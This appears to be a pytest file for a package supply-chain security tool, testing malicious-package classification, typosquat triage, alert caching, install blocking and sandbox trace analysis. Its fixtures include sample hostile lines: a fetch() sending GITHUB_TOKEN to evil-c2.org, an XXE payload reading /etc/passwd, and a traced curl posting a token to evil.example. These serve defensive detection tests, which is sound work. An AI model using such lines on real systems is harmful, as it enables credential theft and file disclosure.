from __future__ import annotations

import json
import sys
from datetime import datetime, timezone
from pathlib import Path

from ca9 import api
from ca9.guard.evaluator import evaluate_command
from ca9.realtime_alerts import (
    ALERTS_CACHE_FILE,
    ALERTS_SCHEMA,
    load_recent_alerts,
    match_recent_alerts,
)

# Allow importing backend scripts directly in tests
_SCRIPTS_DIR = str(Path(__file__).resolve().parents[1] / "scripts")
if _SCRIPTS_DIR not in sys.path:
    sys.path.insert(0, _SCRIPTS_DIR)

import sandbox_detonate  # noqa: E402
import sentinel  # noqa: E402

UTC = timezone.utc


class TestSentinelFirehoseAndBlockPromotion:
    def test_new_exfiltration_host_is_a_block_verdict_kind(self):
        assert "new_exfiltration_host" in sentinel.BLOCK_VERDICT_KINDS
        outcome = sentinel.classify(
            {
                "status": "reviewed",
                "block": [
                    {
                        "kind": "new_exfiltration_host",
                        "path": "index.js",
                        "line": 4,
                        "snippet": "fetch('https://evil-c2.org', { body: process.env.GITHUB_TOKEN })",
                        "detail": "sends GITHUB_TOKEN to evil-c2.org",
                    }
                ],
                "warn": [],
            }
        )
        assert outcome is not None
        verdict, kinds, _evidence = outcome
        assert verdict == "block"
        assert "new_exfiltration_host" in kinds

    def test_fetch_npm_changes_uses_supported_params_and_skips_design_docs(self):
        seen_urls: list[str] = []

        def fake_fetch(url: str):
            seen_urls.append(url)
            payload = {
                "last_seq": "99001",
                "results": [
                    {"id": "_design/app"},
                    {"id": "chalk"},
                    {"id": "CHALK"},
                    {"id": "@scope/pkg"},
                ],
            }
            return {}, json.dumps(payload).encode()

        seq, names = sentinel.fetch_npm_changes(fake_fetch, since_seq="98000", limit=250)
        assert seq == "99001"
        assert names == ["chalk", "@scope/pkg"]
        assert "since=98000" in seen_urls[0]
        assert "limit=250" in seen_urls[0]
        assert "include_docs" not in seen_urls[0]
        assert "feed=" not in seen_urls[0]

    def test_fetch_pypi_rss_recent_parses_updates_packages_and_rejects_dtd(self):
        updates_xml = (
            b"<?xml version='1.0' encoding='UTF-8'?>"
            b"<rss><channel>"
            b"<item><title>requests 2.33.0</title></item>"
            b"<item><title>React_DOM 0.1.0</title></item>"
            b"</channel></rss>"
        )
        packages_xml = (
            b"<?xml version='1.0' encoding='UTF-8'?>"
            b"<rss><channel>"
            b"<item><title>claude-super-sdk added to PyPI</title></item>"
            b"</channel></rss>"
        )

        def fake_fetch(url: str):
            if "updates.xml" in url:
                return {}, updates_xml
            return {}, packages_xml

        items = sentinel.fetch_pypi_rss_recent(fake_fetch)
        assert ("requests", "2.33.0", False) in items
        assert ("react-dom", "0.1.0", False) in items
        assert ("claude-super-sdk", None, True) in items

        # XXE / DTD payload must be safely rejected
        dtd_xml = b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><rss><channel><item><title>evil 1.0</title></item></channel></rss>"
        assert sentinel._parse_rss_items(dtd_xml, is_new=False) == []

    def test_triage_firehose_candidates_splits_watched_vs_slopsquat_tracks(self):
        watchlists = {
            "pypi": ["requests", "fastapi", "pydantic"],
            "npm": ["react-dom", "chalk", "lodash"],
        }
        observed = [
            ("requests", "2.33.0", False),  # Track A: watched takeover check
            ("react-dom", "0.1.0", True),  # Track B: cross-registry slopsquat!
            ("claude-magic-helper", None, True),  # Track B: brand impersonation!
            ("fastapi-sqlalchemy-ai", None, True),  # Track B: conflation!
            ("my-normal-personal-lib-xyz", "0.0.1", True),  # Ignored (low noise)
        ]
        triaged = sentinel.triage_firehose_candidates("pypi", observed, watchlists)
        by_name = {name: track for name, _ver, track in triaged}
        assert by_name["requests"] == "watched"
        assert by_name["react-dom"] == "cross_registry"
        assert by_name["claude-magic-helper"] == "brand_impersonation"
        assert by_name["fastapi-sqlalchemy-ai"] == "conflation"
        assert "my-normal-personal-lib-xyz" not in by_name

    def test_build_recent_alerts_merges_and_promotes_sandbox_confirmed_receipts(self):
        now = datetime(2026, 12, 13, 12, 0, 0, tzinfo=UTC)
        datasets = {
            "npm-suspicious": {
                "packages": [
                    {
                        "name": "obf-pkg",
                        "version": "1.2.3",
                        "previous": "1.2.2",
                        "verdict": "warn",
                        "kinds": ["obfuscation_growth", "new_import_time_network"],
                        "evidence": ["obfuscation_growth index.js"],
                        "reviewed_at": "2026-12-13T11:30:00Z",
                        "published_at": "2026-12-13T11:20:00Z",
                    }
                ]
            },
            "pypi-suspicious": {"packages": []},
        }
        sandbox_results = [
            {
                "ecosystem": "npm",
                "name": "obf-pkg",
                "version": "1.2.3",
                "confirmed_malicious": True,
                "signals": ["sandbox_credential_read", "sandbox_canary_exfiltration"],
                "evidence": ["sandbox read honeyfile .aws/credentials"],
            }
        ]
        payload = sentinel.build_recent_alerts(
            datasets, now=now, max_age_hours=48, sandbox_results=sandbox_results
        )
        assert payload["schema"] == ALERTS_SCHEMA
        assert len(payload["alerts"]) == 1
        alert = payload["alerts"][0]
        assert alert["verdict"] == "block"
        assert alert["sandbox_confirmed"] is True
        assert "sandbox_credential_read" in alert["kinds"]


class TestRealtimeAlertsCacheAndGuardIntegration:
    def test_load_recent_alerts_etag_304_ttl_and_offline_behavior(self, tmp_path: Path):
        doc_v1 = json.dumps(
            {
                "schema": ALERTS_SCHEMA,
                "generated_at": "2026-12-13T12:00:00Z",
                "alerts": [
                    {
                        "ecosystem": "npm",
                        "name": "evil-zero-day",
                        "version": "2.0.1",
                        "verdict": "block",
                        "kinds": ["new_exfiltration_host"],
                        "evidence": ["exfil to c2.invalid"],
                    }
                ],
            }
        ).encode()

        calls: list[str | None] = []

        def fetcher(_url: str, etag: str | None, _timeout: float):
            calls.append(etag)
            if etag == '"etag-1"':
                return 304, '"etag-1"', b""
            return 200, '"etag-1"', doc_v1

        # 1. Cold cache -> fetches 200 OK and caches with ETag
        res1 = load_recent_alerts(
            cache_dir=tmp_path, ttl_seconds=300, fetcher=fetcher, now_ts=1000.0
        )
        assert len(res1) == 1
        assert calls == [None]

        # 2. Within TTL -> serves from cache with ZERO network calls
        res2 = load_recent_alerts(
            cache_dir=tmp_path, ttl_seconds=300, fetcher=fetcher, now_ts=1100.0
        )
        assert len(res2) == 1
        assert calls == [None]

        # 3. Past TTL -> sends If-None-Match ETag, gets 304, keeps cached alerts
        res3 = load_recent_alerts(
            cache_dir=tmp_path, ttl_seconds=300, fetcher=fetcher, now_ts=1400.0
        )
        assert len(res3) == 1
        assert calls == [None, '"etag-1"']

        # 4. Offline mode -> never calls network even past TTL
        res4 = load_recent_alerts(
            offline=True, cache_dir=tmp_path, ttl_seconds=300, fetcher=fetcher, now_ts=9999.0
        )
        assert len(res4) == 1
        assert calls == [None, '"etag-1"']

    def test_guard_blocks_pinned_and_unpinned_from_cached_realtime_alerts(self, tmp_path: Path):
        alerts_doc = {
            "schema": ALERTS_SCHEMA,
            "generated_at": "2026-12-13T12:00:00Z",
            "alerts": [
                {
                    "ecosystem": "pypi",
                    "name": "fast-zero-day",
                    "version": "1.9.9",
                    "verdict": "block",
                    "kinds": ["new_exfiltration_host", "sandbox_credential_read"],
                    "evidence": ["sandbox read honeyfile .ssh/id_ed25519"],
                    "sandbox_confirmed": True,
                }
            ],
        }
        (tmp_path / ALERTS_CACHE_FILE).write_text(json.dumps(alerts_doc), encoding="utf-8")

        pinned = evaluate_command(
            "pip install fast-zero-day==1.9.9", offline=True, cache_dir=tmp_path
        )
        assert pinned.decision == "block"
        assert any(
            f.code == "realtime_sentinel_alert" and "Sandbox-confirmed zero-day" in f.reason
            for f in pinned.findings
        )

        unpinned = evaluate_command("pip install fast-zero-day", offline=True, cache_dir=tmp_path)
        assert unpinned.decision == "block"
        assert any(f.code == "realtime_sentinel_alert" for f in unpinned.findings)

        safe_ver = evaluate_command(
            "pip install fast-zero-day==1.9.8", offline=True, cache_dir=tmp_path
        )
        assert safe_ver.decision == "allow"

        # Match helper direct check
        assert (
            len(
                match_recent_alerts(
                    [{"ecosystem": "pypi", "name": "Fast_Zero_Day", "version": "1.9.9"}],
                    alerts_doc["alerts"],
                )
            )
            == 1
        )


class TestSandboxDetonationAnalyzerAndWorkflowAudit:
    def test_analyze_detonation_trace_catches_honeyfile_canary_c2_and_stays_quiet_on_clean(self):
        canaries = {
            "GITHUB_TOKEN": "ca9_canary_gh_deadbeef",
            "NPM_TOKEN": "ca9_canary_npm_12345678",
        }
        malicious_strace = (
            '101 openat(AT_FDCWD, "/honeyhome/.ssh/id_ed25519", O_RDONLY) = 3\n'
            '101 connect(4, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16) = -1 ENETUNREACH\n'
            '102 execve("/usr/bin/curl", ["curl", "-d", "ca9_canary_gh_deadbeef", "https://evil.example"], 0x0) = 0\n'
        )
        mal = sandbox_detonate.analyze_detonation_trace(malicious_strace, canary_tokens=canaries)
        assert mal["confirmed_malicious"] is True
        assert "sandbox_credential_read" in mal["signals"]
        assert "sandbox_unexpected_network" in mal["signals"]
        assert "sandbox_canary_exfiltration" in mal["signals"]
        assert "sandbox_suspicious_exec" in mal["signals"]

        clean_strace = (
            '201 openat(AT_FDCWD, "/work/package.json", O_RDONLY) = 3\n'
            '201 connect(4, {sa_family=AF_INET, sin_port=htons(8080), sin_addr=inet_addr("127.0.0.1")}, 16) = -1 ECONNREFUSED\n'
            '201 execve("/usr/local/bin/node", ["node", "--version"], 0x0) = 0\n'
        )
        clean = sandbox_detonate.analyze_detonation_trace(clean_strace, canary_tokens=canaries)
        assert clean["confirmed_malicious"] is False
        assert clean["signals"] == []

    def test_realtime_and_feed_workflows_pass_ca9_self_audit(self):
        repo_root = Path(__file__).resolve().parents[1]
        audit = api.audit_workflows(repo_root)
        bad_realtime = [
            f
            for f in audit.get("findings") or ()
            if "sentinel-realtime.yml" in str(f.get("file") or "")
            and str(f.get("action") or "") == "block"
        ]
        assert bad_realtime == []
